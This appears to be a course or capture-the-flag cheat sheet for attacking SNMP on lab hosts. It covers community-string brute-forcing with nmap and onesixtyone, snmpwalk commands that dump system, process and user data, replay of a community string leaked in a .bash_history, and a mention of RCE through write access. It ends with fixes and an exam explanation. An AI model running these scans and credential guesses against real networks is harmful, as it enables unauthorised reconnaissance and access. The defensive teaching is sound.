# SNMP (UDP 161)

SNMP v1/v2c authenticates with a **community string** sent in cleartext; defaults `public` (read)
and `private` (read-write). A walk dumps system info, interfaces, processes, installed software,
users, and custom (enterprise) trees. Hint "a port that talks to anyone who knocks — walk it".

## 1. Find it
```bash
sudo nmap -sU -p 161 --script snmp-info <host>
sudo nmap -sU -p 161 --script snmp-brute <host>                # community brute
onesixtyone -c wordlists/network/snmp-communities.txt <host>   # fast community guessing
```
Non-standard port in the lab: `snmp1.chal.deti:8024/udp` → use `host:port` syntax.

## 2. Walk
```bash
snmpwalk -v2c -c public snmp1.chal.deti:8024 1.3.6.1          # everything
snmpwalk -v2c -c public -On host:8024 1.3.6.1.4.1             # enterprise/private tree (custom data!)
snmpbulkwalk -v2c -c public host:8024 .                       # faster
snmpget -v2c -c public host:8024 1.3.6.1.4.1.99999.1.1.0      # one OID
snmp-check -p 8024 -c public host                             # pretty report
snmpwalk ... | grep -o 'flag{[^}]*}'
```
No net-snmp tools? `python scripts/network/snmp_walk.py host:8024 -c public` (pure-Python, no deps).

**Community from a leak**: a `.env`/history with `SNMP_RO_COMMUNITY=dinastia-ro` or a line like
`snmpwalk -v2c -c dinastia-ro udp:dl-edge01:10161 .1.3.6.1.2.1.1` gives you the community, the
**host** (`dl-edge01` → try it as `dl-edge01.<chall>.chal.deti`, the chall host, the IP) and the
**port** (`10161`, not 161!). Replay it, then walk **everything**, not just the OID in the history:
```bash
snmpwalk -v2c -c dinastia-ro udp:<host>:10161 .1.3.6.1.2.1.1     # what the admin ran (confirms it works)
snmpwalk -v2c -c dinastia-ro udp:<host>:10161 .1                 # then the whole tree
python scripts/network/snmp_walk.py <host>:10161 -c dinastia-ro --oid 1.3.6.1
```
`Timeout: No Response` = wrong community **or** port **or** version (`-v1`), UDP never says "closed".
Find UDP ports: `sudo nmap -sU -p 161,162,1161,10161,16100 <host>`, or `-sU --top-ports 200`.

## Useful OIDs
| OID | Data |
|---|---|
| `1.3.6.1.2.1.1` | system (sysDescr, sysContact, sysName, sysLocation) |
| `1.3.6.1.2.1.2` | interfaces |
| `1.3.6.1.2.1.25.4.2.1.2` / `.5` | running processes / their args (passwords in cmdlines!) |
| `1.3.6.1.2.1.25.6.3.1.2` | installed software |
| `1.3.6.1.4.1.77.1.2.25` | Windows users |
| `1.3.6.1.4.1.*` | vendor/custom — **NET-SNMP-EXTEND / script output** (`1.3.6.1.4.1.8072.1.3`) |

## Write access (`private`)
`snmpset` can change values; NET-SNMP-EXTEND-MIB lets you add a command → RCE.

Seen in: midterm `mt1` (community `dinastia-ro` + `udp:dl-edge01:10161` leaked in a backup's `.bash_history`),
`snmp1` (v2c `public`, flag = output of a status script at `1.3.6.1.4.1.99999.1.1.0`).

## Why it happens
SNMP v1/v2c authenticates with a **community string sent in clear text**, and devices ship with the
defaults `public` (read) and `private` (read-write). Left enabled and reachable, anyone can read
system info, processes with their command lines (passwords!), and custom data trees — or change
settings with `private`.
```
rocommunity public      # /etc/snmp/snmpd.conf — default, readable by anyone who can reach UDP 161
```

## Fix
- Disable SNMP if unused; otherwise **SNMPv3** with authentication + encryption (authPriv).
- If v2c is unavoidable: long random community, read-only, restricted views, ACL to the monitoring
  host only, firewall UDP 161.

**Explain it (exam)**: "Default credentials on SNMP (CWE-1392): the agent accepts the community
`public`, so an `snmpwalk` dumps the enterprise tree where the status script output contains the flag.
Fix: SNMPv3 authPriv or a strong community + ACLs."
